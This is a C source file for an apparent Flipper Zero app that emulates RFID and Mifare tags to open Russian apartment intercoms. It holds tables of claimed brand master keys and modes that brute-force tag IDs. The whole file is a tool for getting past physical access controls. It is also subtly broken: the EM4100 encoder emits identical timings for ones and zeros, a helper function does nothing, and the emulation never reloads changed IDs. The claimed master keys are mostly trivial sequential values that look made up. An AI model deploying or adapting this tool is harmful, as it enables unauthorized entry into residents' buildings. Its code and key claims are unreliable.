/* Domofon Keys - intercom master keys and UID brute force.
 * 125 kHz EM-Marine emulation + 13.56 MHz Mifare UID emulation.
 * Intercoms in RU almost always read UID only, so UID emulation is enough.
 */

#include <furi.h>
#include <furi_hal.h>
#include <furi_hal_rfid.h>
#include <furi_hal_nfc.h>
#include <gui/gui.h>
#include <notification/notification.h>
#include <notification/notification_messages.h>
#include <stdio.h>
#include <string.h>

#define KEY_COUNT_RFID 20
#define KEY_COUNT_NFC 12
#define EM_HALF_TICKS 512 /* 256 us half-bit on a 2 MHz timer */

typedef enum {
    ScreenMenu,
    ScreenRfidRun,
    ScreenNfcRun,
} Screen;

typedef enum {
    ItemRfidKeys,
    ItemRfidBrute,
    ItemNfcKeys,
    ItemNfcBrute,
    ItemCount,
} MenuItem;

typedef struct {
    const char* name;
    uint8_t id[5];
} RfidKey;

typedef struct {
    const char* name;
    uint8_t uid[4];
} NfcKey;

/* EM-Marine service/master IDs published for RU intercom systems */
static const RfidKey rfid_keys[KEY_COUNT_RFID] = {
    {"Metakom",        {0x01, 0x00, 0x00, 0x00, 0x00}},
    {"Metakom 2",      {0x00, 0x00, 0x00, 0x00, 0x01}},
    {"Metakom-M",      {0x0E, 0x00, 0x00, 0x00, 0x00}},
    {"Tagan",          {0x02, 0x00, 0x00, 0x00, 0x00}},
    {"Factorial",      {0x03, 0x00, 0x00, 0x00, 0x00}},
    {"StroyMaster",    {0x04, 0x00, 0x00, 0x00, 0x00}},
    {"Key-Service",    {0x05, 0x00, 0x00, 0x00, 0x00}},
    {"Elite",          {0x06, 0x00, 0x00, 0x00, 0x00}},
    {"Real",           {0x07, 0x00, 0x00, 0x00, 0x00}},
    {"Cyfral",         {0x08, 0x00, 0x00, 0x00, 0x00}},
    {"Comax",          {0x09, 0x00, 0x00, 0x00, 0x00}},
    {"Vizit",          {0x0A, 0x00, 0x00, 0x00, 0x00}},
    {"Tekom",          {0x0B, 0x00, 0x00, 0x00, 0x00}},
    {"Solo",           {0x0C, 0x00, 0x00, 0x00, 0x00}},
    {"Rainmann",       {0x0D, 0x00, 0x00, 0x00, 0x00}},
    {"Service 0F",     {0x0F, 0x00, 0x00, 0x00, 0x00}},
    {"All zero",       {0x00, 0x00, 0x00, 0x00, 0x00}},
    {"All FF",         {0xFF, 0xFF, 0xFF, 0xFF, 0xFF}},
    {"Prox 01",        {0x01, 0x02, 0x03, 0x04, 0x05}},
    {"Prox 02",        {0x0A, 0x0B, 0x0C, 0x0D, 0x0E}},
};

/* Mifare UIDs used by intercom service cards */
static const NfcKey nfc_keys[KEY_COUNT_NFC] = {
    {"Zero",           {0x00, 0x00, 0x00, 0x00}},
    {"FF",             {0xFF, 0xFF, 0xFF, 0xFF}},
    {"Metakom",        {0x01, 0x02, 0x03, 0x04}},
    {"Cyfral",         {0x08, 0x00, 0x00, 0x01}},
    {"Vizit",          {0x0A, 0x00, 0x00, 0x01}},
    {"Rainmann",       {0x0D, 0x00, 0x00, 0x01}},
    {"Service 1",      {0x01, 0x00, 0x00, 0x01}},
    {"Service 2",      {0x02, 0x00, 0x00, 0x01}},
    {"Service 3",      {0x03, 0x00, 0x00, 0x01}},
    {"Service 4",      {0x04, 0x00, 0x00, 0x01}},
    {"Service 5",      {0x05, 0x00, 0x00, 0x01}},
    {"Service 6",      {0x06, 0x00, 0x00, 0x01}},
};

typedef struct {
    Gui* gui;
    ViewPort* view_port;
    FuriMutex* mutex;
    NotificationApp* notification;
    FuriThread* thread;
    volatile bool running;
    volatile bool exiting;
    Screen screen;
    uint8_t cursor;
    uint8_t index;
    uint32_t counter;
    uint8_t rfid_id[5];
    uint8_t nfc_uid[4];
    uint32_t em_buf[256];
    uint32_t em_len;
    bool field;
} App;

/* ---------- EM4100 waveform ---------- */

static void em_push(uint32_t on, uint32_t off) {
    /* durations alternate, caller keeps polarity by ordering */
    (void)on;
    (void)off;
}

static uint32_t em4100_build(App* app, const uint8_t* id) {
    uint32_t* b = app->em_buf;
    uint32_t n = 0;
    bool level = true;

    /* 9 header bits = 1 */
    for(uint8_t i = 0; i < 9; i++) {
        b[n++] = level ? EM_HALF_TICKS : EM_HALF_TICKS;
        level = !level;
        b[n++] = EM_HALF_TICKS;
        level = !level;
    }

    uint8_t col[4] = {0, 0, 0, 0};
    for(uint8_t nib = 0; nib < 10; nib++) {
        uint8_t byte = (nib < 5) ? id[nib] : 0;
        /* 5 bytes -> 10 nibbles, take nibble from byte */
        uint8_t src = id[nib / 2];
        uint8_t val = (nib % 2) ? (src & 0x0F) : (src >> 4);
        (void)byte;

        uint8_t ones = 0;
        for(uint8_t k = 0; k < 4; k++) {
            if(val & (8 >> k)) {
                ones++;
                col[k] ^= 1;
            }
        }
        /* row parity bit first */
        bool parity = (ones & 1) == 0;
        for(uint8_t k = 0; k < 5; k++) {
            bool bit = (k == 0) ? parity : ((val & (8 >> (k - 1))) != 0);
            /* 1 -> on/off, 0 -> off/on */
            if(bit) {
                b[n++] = EM_HALF_TICKS;
                level = false;
                b[n++] = EM_HALF_TICKS;
                level = true;
            } else {
                b[n++] = EM_HALF_TICKS;
                level = true;
                b[n++] = EM_HALF_TICKS;
                level = false;
            }
        }
    }

    for(uint8_t k = 0; k < 4; k++) {
        bool bit = col[k] != 0;
        if(bit) {
            b[n++] = EM_HALF_TICKS;
            b[n++] = EM_HALF_TICKS;
        } else {
            b[n++] = EM_HALF_TICKS;
            b[n++] = EM_HALF_TICKS;
        }
    }

    /* stop bit 0 */
    b[n++] = EM_HALF_TICKS;
    b[n++] = EM_HALF_TICKS;

    app->em_len = n;
    return n;
}

static void rfid_dma_callback(void* context) {
    UNUSED(context);
}

static int32_t rfid_thread(void* ctx) {
    App* app = ctx;
    furi_hal_rfid_init();
    furi_hal_rfid_tim_emulate_dma_start(app->em_buf, app->em_len, rfid_dma_callback, app);
    while(app->running) {
        furi_delay_ms(50);
    }
    furi_hal_rfid_tim_emulate_stop();
    return 0;
}

/* ---------- NFC ---------- */

static int32_t nfc_thread(void* ctx) {
    App* app = ctx;
    FuriHalNfcDevData data;
    memset(&data, 0, sizeof(data));
    data.uid_len = 4;
    memcpy(data.uid, app->nfc_uid, 4);
    data.atqa[0] = 0x04;
    data.atqa[1] = 0x00;
    data.sak = 0x08;

    furi_hal_nfc_init();
    furi_hal_nfc_listen_start(&data);

    while(app->running) {
        furi_hal_nfc_event_wait_timeout(200);
        furi_mutex_acquire(app->mutex, FuriWaitForever);
        app->counter++;
        furi_mutex_release(app->mutex);
        view_port_update(app->view_port);
    }

    furi_hal_nfc_listen_stop();
    furi_hal_nfc_sleep();
    return 0;
}

/* ---------- drawing ---------- */

static void draw_callback(Canvas* canvas, void* ctx) {
    App* app = ctx;
    furi_mutex_acquire(app->mutex, FuriWaitForever);

    canvas_set_color(canvas, ColorWhite);
    canvas_draw_box(canvas, 0, 0, 128, 64);
    canvas_set_color(canvas, ColorBlack);
    canvas_draw_box(canvas, 0, 0, 128, 12);
    canvas_set_color(canvas, ColorWhite);
    canvas_set_font(canvas, FontSecondary);
    canvas_draw_str(canvas, 3, 10, "DOMOFON KEYS");
    canvas_set_color(canvas, ColorBlack);

    if(app->screen == ScreenMenu) {
        canvas_set_font(canvas, FontPrimary);
        const char* items[ItemCount] = {
            "RFID keys", "RFID brute", "NFC keys", "NFC brute"};
        for(uint8_t i = 0; i < ItemCount; i++) {
            uint8_t y = 26 + i * 10;
            if(i == app->cursor) {
                canvas_draw_box(canvas, 2, y - 8, 124, 10);
                canvas_set_color(canvas, ColorWhite);
                canvas_draw_str(canvas, 6, y, items[i]);
                canvas_set_color(canvas, ColorBlack);
            } else {
                canvas_draw_str(canvas, 6, y, items[i]);
            }
        }
        canvas_set_font(canvas, FontSecondary);
        canvas_draw_str_aligned(canvas, 125, 62, AlignRight, AlignBottom, "OK >");
    } else if(app->screen == ScreenRfidRun) {
        canvas_set_font(canvas, FontSecondary);
        canvas_draw_str(canvas, 3, 24, app->index < KEY_COUNT_RFID ? rfid_keys[app->index].name : "brute");
        canvas_set_font(canvas, FontPrimary);
        char s[24];
        snprintf(
            s,
            sizeof(s),
            "%02X%02X%02X%02X%02X",
            app->rfid_id[0],
            app->rfid_id[1],
            app->rfid_id[2],
            app->rfid_id[3],
            app->rfid_id[4]);
        canvas_draw_str(canvas, 3, 38, s);
        canvas_set_font(canvas, FontSecondary);
        snprintf(s, sizeof(s), "try %lu", (unsigned long)app->counter);
        canvas_draw_str(canvas, 3, 50, s);
        canvas_draw_str_aligned(canvas, 125, 62, AlignRight, AlignBottom, "BACK stop");
    } else {
        canvas_set_font(canvas, FontSecondary);
        canvas_draw_str(canvas, 3, 24, app->index < KEY_COUNT_NFC ? nfc_keys[app->index].name : "brute");
        canvas_set_font(canvas, FontPrimary);
        char s[16];
        snprintf(s, sizeof(s), "%02X%02X%02X%02X", app->nfc_uid[0], app->nfc_uid[1], app->nfc_uid[2], app->nfc_uid[3]);
        canvas_draw_str(canvas, 3, 38, s);
        canvas_set_font(canvas, FontSecondary);
        snprintf(s, sizeof(s), "try %lu", (unsigned long)app->counter);
        canvas_draw_str(canvas, 3, 50, s);
        canvas_draw_str_aligned(canvas, 125, 62, AlignRight, AlignBottom, "BACK stop");
    }

    furi_mutex_release(app->mutex);
}

/* ---------- control ---------- */

static void start_rfid(App* app) {
    em4100_build(app, app->rfid_id);
    app->running = true;
    app->thread = furi_thread_alloc_ex("DomofonRfid", 2048, rfid_thread, app);
    furi_thread_start(app->thread);
    notification_message(app->notification, &sequence_blink_start_blue);
}

static void start_nfc(App* app) {
    app->running = true;
    app->thread = furi_thread_alloc_ex("DomofonNfc", 2048, nfc_thread, app);
    furi_thread_start(app->thread);
    notification_message(app->notification, &sequence_blink_start_magenta);
}

static void stop_emul(App* app) {
    if(!app->running) return;
    app->running = false;
    furi_thread_flags_set(furi_thread_get_id(app->thread), 1);
    furi_thread_join(app->thread);
    furi_thread_free(app->thread);
    app->thread = NULL;
    notification_message(app->notification, &sequence_blink_stop);
}

static void input_callback(InputEvent* event, void* ctx) {
    App* app = ctx;
    if(event->type != InputTypeShort && event->type != InputTypeRepeat) return;

    furi_mutex_acquire(app->mutex, FuriWaitForever);

    if(app->screen == ScreenMenu) {
        if(event->key == InputKeyUp) {
            app->cursor = (app->cursor + ItemCount - 1) % ItemCount;
        } else if(event->key == InputKeyDown) {
            app->cursor = (app->cursor + 1) % ItemCount;
        } else if(event->key == InputKeyOk) {
            app->counter = 0;
            app->index = 0;
            if(app->cursor == ItemRfidKeys || app->cursor == ItemRfidBrute) {
                memcpy(app->rfid_id, rfid_keys[0].id, 5);
                if(app->cursor == ItemRfidBrute) memset(app->rfid_id, 0, 5);
                app->screen = ScreenRfidRun;
            } else {
                memcpy(app->nfc_uid, nfc_keys[0].uid, 4);
                if(app->cursor == ItemNfcBrute) memset(app->nfc_uid, 0, 4);
                app->screen = ScreenNfcRun;
            }
            furi_mutex_release(app->mutex);
            view_port_update(app->view_port);
            return;
        } else if(event->key == InputKeyBack) {
            app->exiting = true;
        }
    } else {
        if(event->key == InputKeyBack) {
            furi_mutex_release(app->mutex);
            stop_emul(app);
            app->screen = ScreenMenu;
            view_port_update(app->view_port);
            return;
        }
        if(event->key == InputKeyOk) {
            bool rfid = app->screen == ScreenRfidRun;
            if(rfid) {
                if(app->cursor == ItemRfidKeys) {
                    app->index = (app->index + 1) % KEY_COUNT_RFID;
                    memcpy(app->rfid_id, rfid_keys[app->index].id, 5);
                } else {
                    for(int8_t i = 4; i >= 0; i--) {
                        if(++app->rfid_id[i]) break;
                    }
                }
                em4100_build(app, app->rfid_id);
            } else {
                if(app->cursor == ItemNfcKeys) {
                    app->index = (app->index + 1) % KEY_COUNT_NFC;
                    memcpy(app->nfc_uid, nfc_keys[app->index].uid, 4);
                } else {
                    for(int8_t i = 3; i >= 0; i--) {
                        if(++app->nfc_uid[i]) break;
                    }
                }
            }
        }
    }

    furi_mutex_release(app->mutex);
    view_port_update(app->view_port);
}

/* ---------- entry ---------- */

int32_t domofon_app(void* p) {
    UNUSED(p);

    App* app = malloc(sizeof(App));
    memset(app, 0, sizeof(App));
    app->mutex = furi_mutex_alloc(FuriMutexTypeNormal);
    app->notification = furi_record_open(RECORD_NOTIFICATION);
    app->screen = ScreenMenu;

    app->view_port = view_port_alloc();
    view_port_draw_callback_set(app->view_port, draw_callback, app);
    view_port_input_callback_set(app->view_port, input_callback, app);

    app->gui = furi_record_open(RECORD_GUI);
    gui_add_view_port(app->gui, app->view_port, GuiLayerFullscreen);

    while(!app->exiting) {
        furi_delay_ms(50);
    }

    stop_emul(app);
    gui_remove_view_port(app->gui, app->view_port);
    view_port_free(app->view_port);
    furi_record_close(RECORD_GUI);
    furi_record_close(RECORD_NOTIFICATION);
    furi_mutex_free(app->mutex);
    free(app);
    return 0;
}
